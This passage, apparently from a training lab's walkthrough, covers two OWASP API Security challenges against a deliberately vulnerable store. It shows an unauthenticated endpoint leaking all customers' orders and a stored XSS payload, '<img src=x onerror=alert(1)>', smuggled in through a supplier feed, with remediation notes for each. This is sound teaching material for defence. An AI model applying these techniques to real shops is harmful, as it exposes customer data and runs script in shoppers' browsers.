{"orders":[{"id":5002,"customer_id":102,"status":"confirmed","total":"229.00","created_at":"2026-01-01T00:00:00Z","customer":{"id":102,"name":"Bob Wilson","email":"bob@tech-store.com"},"items":[{"product_id":1003,"name":"27-inch Monitor","quantity":1,"unit_price":"229.00","subtotal":"229.00"}],"payment":null},{"id":5001,"customer_id":101,"status":"confirmed","total":"29.00","created_at":"2026-01-01T00:00:00Z","customer":{"id":101,"name":"Alice Morgan","email":"alice@tech-store.com"},"items":[{"product_id":1002,"name":"Wireless Mouse","quantity":1,"unit_price":"29.00","subtotal":"29.00"}],"payment":null}]}
```

**Expected result:** HTTP 200 without authentication. In the reset lab the response includes Alice and Bob’s orders; if further purchases exist, the same array includes every stored order, newest first.

##### Step 4. Verify excessive information and lack of inventory control

Inspect customer, items and payment for records belonging to different customer_id values. Compare this response to the protected v1 listing. For newly paid orders, payment contains only fictional masked metadata; seeded orders have payment:null.

**Request**

```text
GET /api/v2/orders-test HTTP/1.1
Host: 10.10.10.10:8090
```

**Expected result:** The unmanaged endpoint leaks all customers’ order histories, names, emails, purchased items, quantities, prices and any available masked payment brand/last4/status. It is absent from the official Swagger API inventory.

#### Root cause

A published experimental v2 endpoint is missing from the managed API inventory, requires no authentication or customer-level authorization, and returns all orders with unnecessary customer and purchase details.

#### Remediation

Inventory all API versions and published endpoints. Retire obsolete/experimental routes; otherwise apply consistent JWT verification, customer-scoped authorization and data minimization.

#### Verification after fix

GET /api/v2/orders-test without an Authorization header must return HTTP 404 if retired or HTTP 401 if protected. A retained route must return only orders the authenticated customer can access, omitting unnecessary personal/payment metadata.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---

## API10:2023 — Unsafe Consumption of APIs

Challenge 10 of 10

**Unsafe consumption of third-party APIs**

### Challenge Objective

The store imports product updates from its external supplier, Meridian Supply.

**Is it possible to execute malicious JavaScript in the store through the supplier?**

### Technical walkthrough

Reveal the complete lab procedure: HTTP requests, API responses, expected results, root cause and remediation.

#### Step-by-step exploitation

##### Step 1. Insert HTML into the supplier description

Open http://10.10.10.10:8091/supplier/login and sign in as admin/admin. Locate Wireless Headphones, replace only its description with the proof-of-concept HTML and save; keep price at 79.99. You can inspect the equivalent PATCH from the supplier portal in Burp.

**Request**

```text
PATCH /supplier/products/SUP-1002 HTTP/1.1
Host: 10.10.10.10:8091
Cookie: meridian_session=<SUPPLIER_SESSION>
Content-Type: application/json

{"price":"79.99","description":"<img src=x onerror=alert(1)>"}
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":"SUP-1002","name":"Wireless Headphones","price":"79.99","description":"<img src=x onerror=alert(1)>","version":2}}
```

**Expected result:** The supplier saves a newer product revision; version 2 is illustrative for a freshly reset lab. The response excerpt omits image_url and timestamps. The store has not synchronized it yet.

##### Step 2. Identify the supplier revision awaiting import

Sign in to Super Insecure Tech Store as Shop Admin, open /integrations and select Refresh pending. Alternatively capture its authenticated API call.

**Request**

```text
GET /api/v1/admin/integrations/supplier/pending HTTP/1.1
Host: 10.10.10.10:8090
Authorization: Bearer <ADMIN_TOKEN>
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"pending":[{"id":"SUP-1002","name":"Wireless Headphones","description":"<img src=x onerror=alert(1)>","price":"79.99","version":2}]}
```

**Expected result:** The pending list includes SUP-1002 because its supplier revision is newer than the version imported by the store. The excerpt omits optional metadata.

##### Step 3. Import the supplier-controlled description

In Integrations click Update Pending Products. Observe the API request with Burp: the store retrieves data from the third-party feed and persists the modified description without sanitizing it.

**Request**

```text
POST /api/v1/admin/integrations/supplier/sync HTTP/1.1
Host: 10.10.10.10:8090
Authorization: Bearer <ADMIN_TOKEN>
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"updated":1,"details":[{"id":"SUP-1002","price":"79.99","description":"<img src=x onerror=alert(1)>"}]}
```

**Expected result:** The import reports one updated supplier product (when only SUP-1002 is pending). The new HTML is stored as the product description, while the unit price stays 79.99.

##### Step 4. Confirm stored XSS in the customer browser

First query the product to confirm its description includes the HTML. Then open /shop in a fresh browser tab and locate Wireless Headphones. A JSON string alone is not proof of JavaScript execution; the browser alert is the evidence.

**Request**

```text
GET /api/v1/products/1101 HTTP/1.1
Host: 10.10.10.10:8090

Open http://10.10.10.10:8090/shop in the browser
```

**Response**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1101,"name":"Wireless Headphones","price":"79.99","description":"<img src=x onerror=alert(1)>"}}
```

**Expected result:** The product API returns the unescaped stored HTML, and the storefront renders it as HTML. The browser executes alert(1), displaying 1. The example product response includes only relevant fields.

#### Root cause

The store trusts a third-party product feed and persists its description as HTML, then the React storefront renders supplier-controlled values with dangerouslySetInnerHTML without sanitization.

#### Remediation

Validate supplier payloads, render untrusted descriptions as escaped text (or sanitize with a strict HTML allowlist), and add defense-in-depth CSP. Keep price validation and other supplier integrity checks.

#### Verification after fix

After saving and synchronizing the same supplier description, GET /api/v1/products/1101 may return safe text or sanitized markup, but opening /shop must never execute JavaScript from that description.

Instructions are based on the repository’s HTTP smoke tests and seeded laboratory data. Run only in an isolated environment; modified state can be restored with Reset Lab Data.

---
